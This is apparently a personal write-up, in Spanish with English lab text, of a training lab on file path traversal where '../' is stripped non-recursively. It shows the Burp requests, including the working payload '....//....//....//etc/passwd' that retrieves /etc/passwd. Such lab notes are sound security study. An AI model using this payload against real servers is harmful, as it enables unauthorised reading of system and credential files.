## Lab: 
Lab: File path traversal, traversal sequences stripped non-recursively

# Objetivo y vulnerabilidad:
This lab contains a path traversal vulnerability in the display of product images.

The application strips path traversal sequences from the user-supplied filename before using it.

To solve the lab, retrieve the contents of the /etc/passwd file.

# Herramientas:
-Burpsuite
-Navegador
-Intercept
-repeater

## Paso a paso y Resultado
Al igual que el ejercicio anterior, necesitamos reconocer el archivo /etc/passwd
Podríamo buscarlo en el mismo get, pero con distinto path.
Vamos a GET /image?filename=../etc/passwd
Devuelve : 
HTTP/2 400 Bad Request
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Content-Length: 14

"No such file"

Entonces hacemos varias pruebas por el estilo:
GET /image?filename=...//etc/passwd HTTP/2
GET /image?filename=....//....etc/passwd HTTP/2
GET /image?filename=....//....//....//etc/passwd HTTP/2
Que finalmente devuelve el archivo completo (Evidencia.png)